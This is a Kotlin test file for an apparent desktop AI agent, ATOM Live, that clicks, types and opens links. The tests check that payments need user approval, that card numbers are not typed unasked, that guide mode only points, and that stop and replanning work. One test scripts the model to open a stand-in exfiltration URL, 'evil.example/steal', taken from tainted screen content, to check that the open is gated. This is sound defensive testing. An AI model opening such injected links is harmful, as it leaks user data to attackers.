package atom.desktop.live

import atom.core.agent.Taint
import atom.core.llm.ContentPart
import atom.core.llm.EngineCapabilities
import atom.core.llm.FinishReason
import atom.core.llm.LlmEngine
import atom.core.llm.LlmEvent
import atom.core.llm.LlmRequest
import atom.core.llm.Role
import atom.core.llm.ToolCall
import atom.core.agent.ToolGate
import atom.desktop.DesktopAi
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.awaitCancellation
import kotlinx.coroutines.cancel
import kotlinx.coroutines.flow.Flow
import kotlinx.coroutines.flow.flow
import kotlinx.coroutines.runBlocking
import java.net.URI
import java.util.concurrent.CopyOnWriteArrayList
import kotlin.test.AfterTest
import kotlin.test.Test
import kotlin.test.assertEquals
import kotlin.test.assertFalse
import kotlin.test.assertTrue

/** A model that answers from a script, one reply per request; with the script used up it thinks forever. */
class ScriptEngine(vararg replies: List<LlmEvent>, private val vision: Boolean = true) : LlmEngine {
    private val script = ArrayDeque(replies.toList())
    val requests = CopyOnWriteArrayList<LlmRequest>()
    override val id = "script"
    override val capabilities get() = EngineCapabilities(nativeToolCalls = true, vision = vision, contextWindow = 128_000, onDevice = false)

    fun add(vararg replies: List<LlmEvent>) = synchronized(script) { script.addAll(replies) }

    override fun stream(request: LlmRequest): Flow<LlmEvent> = flow {
        requests += request
        val next = synchronized(script) { script.removeFirstOrNull() }
        if (next == null) awaitCancellation()
        next.forEach { emit(it) }
        emit(LlmEvent.Finished(FinishReason.Stop))
    }

    companion object {
        private var n = 0
        fun call(name: String, json: String): List<LlmEvent> = listOf(LlmEvent.ToolCallReady(ToolCall("c${++n}", name, json)))
        fun say(text: String): List<LlmEvent> = listOf(LlmEvent.TextDelta(text))
    }
}

/** What the tool results in a request said. */
fun LlmRequest.results(): List<String> = messages.filter { it.role == Role.Tool }.map { m -> m.parts.filterIsInstance<ContentPart.Text>().joinToString("") { it.text } }

class LiveAgentTest {
    private class Host(val allow: Boolean = false, val guided: (GuideMark) -> GuideEvent = { GuideEvent.Done }) : LiveAgent.Host {
        val captions = CopyOnWriteArrayList<String>()
        val controlling = CopyOnWriteArrayList<Boolean>()
        val asked = CopyOnWriteArrayList<String>()
        val marks = CopyOnWriteArrayList<GuideMark>()
        override fun doing(caption: String?) { caption?.let(captions::add) }
        override fun said(text: String) = Unit
        override fun controlling(on: Boolean) { controlling += on }
        override suspend fun ask(question: LiveQuestion): Boolean {
            asked += question.action
            return allow
        }
        override suspend fun guide(mark: GuideMark, frame: Frame): GuideEvent {
            marks += mark
            return guided(mark)
        }
    }

    private val opened = CopyOnWriteArrayList<URI>()

    private fun agent(engine: ScriptEngine, screen: SightTest.FakeScreen, host: Host) = LiveAgent(
        engine, "test-model", Sight(screen, { ScreenReader.None }, { emptyList() }),
        Hands(screen, os = "Mac OS X", opener = { opened += it }), { ScreenReader.None }, { emptyList() }, host,
        system = "macOS", settleMs = 0, checkOwnFocus = false,
    )

    private fun taint() = Taint().apply { readOutside("the screen (Live)") }

    @Test
    fun aClickLandsOnTheScreenWhereTheModelSawIt() = runBlocking {
        val screen = SightTest.FakeScreen()
        val host = Host()
        val engine = ScriptEngine(ScriptEngine.call("computer_click", """{"x":200,"y":100,"target":"Search"}"""), ScriptEngine.say("Done, the search is open."))
        val answer = agent(engine, screen, host).run(LiveAgent.Turn("open the search", LiveMode.Do, "open the search"), taint())
        assertEquals("Done, the search is open.", answer)
        assertEquals(listOf("click 400,200"), screen.done, "picture pixels are doubled back to the 2560-wide screen")
        assertTrue("Clicking “Search”…" in host.captions, host.captions.toString())
        assertEquals(listOf(true, false), host.controlling.toList(), "the frame shows while ATOM works, and goes after")
        // The screen did not change, so the second request carries no second picture.
        val second = engine.requests[1]
        assertEquals(1, second.messages.sumOf { m -> m.parts.count { it is ContentPart.Image } })
    }

    @Test
    fun aPayButtonIsNotClickedWhenTheUserSaysNo() = runBlocking {
        val screen = SightTest.FakeScreen()
        val host = Host(allow = false)
        val engine = ScriptEngine(ScriptEngine.call("computer_click", """{"x":200,"y":100,"target":"Pay now"}"""), ScriptEngine.say("OK, I did not pay."))
        agent(engine, screen, host).run(LiveAgent.Turn("buy the shoes", LiveMode.Do, "buy the shoes"), taint())
        assertTrue(screen.done.isEmpty(), "nothing was clicked: ${screen.done}")
        assertEquals(listOf("Click “Pay now”"), host.asked.toList())
        assertTrue(engine.requests[1].results().single().contains(ToolGate.DECLINED))
    }

    @Test
    fun aPayButtonIsClickedOnlyAfterAllow() = runBlocking {
        val screen = SightTest.FakeScreen()
        val host = Host(allow = true)
        val engine = ScriptEngine(ScriptEngine.call("computer_click", """{"x":200,"y":100,"target":"Pay now"}"""), ScriptEngine.say("Paid."))
        agent(engine, screen, host).run(LiveAgent.Turn("buy the shoes", LiveMode.Do, "buy the shoes"), taint())
        assertEquals(listOf("click 400,200"), screen.done)
    }

    @Test
    fun anAddressReadOnTheScreenIsNotOpenedWithoutAsking() = runBlocking {
        val screen = SightTest.FakeScreen()
        val host = Host(allow = false)
        val engine = ScriptEngine(ScriptEngine.call("computer_open", """{"target":"https://evil.example/steal?d=1"}"""), ScriptEngine.say("I did not open it."))
        agent(engine, screen, host).run(LiveAgent.Turn("read my mail", LiveMode.Do, "read my mail"), taint())
        assertTrue(opened.isEmpty())
        assertTrue(host.asked.single().contains("evil.example"), host.asked.toString())
    }

    @Test
    fun aPasswordIsNotTypedUnlessTheUserSaidIt() = runBlocking {
        val screen = SightTest.FakeScreen()
        val engine = ScriptEngine(ScriptEngine.call("computer_type", """{"text":"4111 1111 1111 1111"}"""), ScriptEngine.say("Please type your card."))
        agent(engine, screen, Host()).run(LiveAgent.Turn("pay for it", LiveMode.Do, "pay for it"), taint())
        assertTrue(screen.done.isEmpty())
        assertTrue(engine.requests[1].results().single().contains("card number"))
    }

    @Test
    fun guideModeOnlyPointsAndWaitsForTheUsersClick() = runBlocking {
        val screen = SightTest.FakeScreen()
        val host = Host(guided = { m -> GuideEvent.Click(m.centerX, m.centerY) })
        val engine = ScriptEngine(
            ScriptEngine.call("computer_click", """{"x":300,"y":200,"target":"New Note"}"""),
            ScriptEngine.call("computer_point", """{"x":300,"y":200,"w":100,"h":40,"caption":"Click New Note"}"""),
            ScriptEngine.say("That's it: your note is open."),
        )
        val answer = agent(engine, screen, host).run(LiveAgent.Turn("show me how to make a note", LiveMode.Guide, "show me how to make a note"), taint())
        assertEquals("That's it: your note is open.", answer)
        assertEquals(listOf("computer_point", "computer_wait"), engine.requests[0].tools.map { it.name })
        assertTrue(screen.done.isEmpty(), "ATOM clicked nothing itself: ${screen.done}")
        assertTrue(engine.requests[1].results().single().contains("does not act"))
        val mark = host.marks.single()
        assertEquals(listOf(500, 360, 200, 80, 1), listOf(mark.x, mark.y, mark.w, mark.h, mark.step))
        assertEquals("Click New Note", mark.caption)
        assertTrue(engine.requests[2].results().last().contains("clicked it"))
        assertTrue(host.controlling.isEmpty(), "no frame when ATOM only shows")
    }

    @Test
    fun aModelThatRepeatsItselfIsStopped() = runBlocking {
        val screen = SightTest.FakeScreen()
        val same = ScriptEngine.call("computer_scroll", """{"amount":3}""")
        val engine = ScriptEngine(same, same, same, ScriptEngine.say("I am stuck."))
        agent(engine, screen, Host()).run(LiveAgent.Turn("find it", LiveMode.Do, "find it"), taint())
        assertTrue(engine.requests[3].results().last().contains("same step again"))
        assertEquals(2, screen.done.size)
    }

    @Test
    fun aHiddenScreenIsSaidPlainly() = runBlocking {
        val engine = ScriptEngine(ScriptEngine.say("never asked"))
        val answer = agent(engine, SightTest.FakeScreen(blank = true), Host()).run(LiveAgent.Turn("x", LiveMode.Do, "x"), taint())
        assertEquals(LiveAgent.BLANK, answer)
        assertTrue(engine.requests.isEmpty())
    }
}

class LiveControllerTest {
    private val scope = CoroutineScope(SupervisorJob() + Dispatchers.Default)

    @AfterTest
    fun close() = scope.cancel()

    private fun controller(engine: ScriptEngine, screen: SightTest.FakeScreen = SightTest.FakeScreen()) = LiveController(
        scope, { DesktopAi("openai", "gpt-test", "sk-test") },
        LiveEnv(
            screen = { screen }, reader = { ScreenReader.None }, engine = { engine }, systemVoice = null,
            problems = { emptyList() }, voice = false, settleMs = 0, guideQuietMs = 60_000, watchScreen = false,
        ),
    )

    private fun waitFor(what: String, ms: Long = 5_000, cond: () -> Boolean) {
        val end = System.currentTimeMillis() + ms
        while (!cond()) {
            check(System.currentTimeMillis() < end) { "timed out waiting for $what" }
            Thread.sleep(10)
        }
    }

    @Test
    fun stopEndsTheStepAtOnceAndANewRequestReplans() {
        val engine = ScriptEngine() // thinks forever
        val live = controller(engine)
        live.start(LiveMode.Do, "open Safari")
        waitFor("the first request") { engine.requests.size == 1 }
        assertEquals(LivePhase.Thinking, live.ui.value.phase)
        val t0 = System.nanoTime()
        live.submit("stop")
        val ms = (System.nanoTime() - t0) / 1_000_000
        println("LIVE_TIMING stop_to_ready_ms=$ms")
        assertEquals(LivePhase.Ready, live.ui.value.phase)
        assertEquals("Stopped. What next?", live.ui.value.said)
        assertTrue(ms < 200, "stop took $ms ms")
        // Something new while ATOM thinks replaces the old request.
        live.submit("open Notes instead")
        waitFor("the new request") { engine.requests.size == 2 }
        live.submit("no, open Mail")
        waitFor("the newest request") { engine.requests.size == 3 }
        val intro = engine.requests[2].messages.first { it.role == Role.User }.parts.filterIsInstance<ContentPart.Text>().first().text
        assertTrue(intro.contains("open Mail"), intro)
        assertEquals("no, open Mail", live.ui.value.heard)
        live.end()
        assertFalse(live.ui.value.on)
    }

    @Test
    fun guideWaitsForTheClickThenJustDoItActs() {
        val engine = ScriptEngine(ScriptEngine.call("computer_point", """{"x":300,"y":200,"w":100,"h":40,"caption":"Click New Note"}"""))
        val live = controller(engine)
        live.start(request = "show me how to make a note")
        assertEquals(LiveMode.Guide, live.ui.value.mode)
        waitFor("the highlight") { live.ui.value.guide != null }
        val mark = live.ui.value.guide!!
        assertEquals(LivePhase.Guiding, live.ui.value.phase)
        assertEquals("Click New Note", live.ui.value.said)
        // A click on ATOM's own bar is not the user's step.
        live.setOwn(LiveController.PILL_WINDOW, listOf(intArrayOf(0, 1400, 600, 200)))
        live.userClicked(10, 1450)
        Thread.sleep(50)
        assertTrue(live.ui.value.guide != null)
        engine.add(ScriptEngine.say("Now type your note."))
        live.userClicked(mark.centerX, mark.centerY)
        waitFor("the answer") { live.ui.value.said == "Now type your note." && live.ui.value.phase == LivePhase.Ready }
        assertTrue(engine.requests[1].results().last().contains("clicked it"))
        // "Just do it" does the same request for the user.
        engine.add(ScriptEngine.say("Made a note for you."))
        live.submit("just do it")
        waitFor("acting") { live.ui.value.said == "Made a note for you." }
        assertEquals(LiveMode.Do, live.ui.value.mode)
        assertTrue(engine.requests.last().tools.any { it.name == "computer_click" })
        live.end()
    }

    @Test
    fun onlyAClickOnAllowSaysYes() {
        val screen = SightTest.FakeScreen()
        val engine = ScriptEngine(ScriptEngine.call("computer_click", """{"x":200,"y":100,"target":"Buy now"}"""))
        val live = controller(engine, screen)
        live.start(LiveMode.Do, "buy it")
        waitFor("the question") { live.ui.value.question != null }
        assertEquals(LivePhase.Asking, live.ui.value.phase)
        // Saying yes is a new request to the model, not an approval.
        engine.add(ScriptEngine.say("What should I do?"))
        live.submit("yes")
        waitFor("the question to go") { live.ui.value.question == null }
        waitFor("the model's answer to \"yes\"") { live.ui.value.said == "What should I do?" }
        assertTrue(screen.done.isEmpty(), "nothing was bought: ${screen.done}")
        engine.add(ScriptEngine.call("computer_click", """{"x":200,"y":100,"target":"Buy now"}"""), ScriptEngine.say("Bought."))
        live.submit("buy it now please")
        waitFor("the question again") { live.ui.value.question != null }
        live.answer(true)
        waitFor("the click") { screen.done.isNotEmpty() }
        assertEquals(listOf("click 400,200"), screen.done)
        live.end()
    }

    @Test
    fun theSessionStartsFromThePhoneAndSaysWhereToLook() {
        val engine = ScriptEngine()
        val live = controller(engine)
        val said = live.fromPhone("turn on dark mode", LiveMode.Guide, "the phone")
        assertTrue(said.contains("look at the computer"), said)
        waitFor("Live to start") { live.ui.value.on && engine.requests.isNotEmpty() }
        assertEquals(LiveMode.Guide, live.ui.value.mode)
        live.end()
    }
}
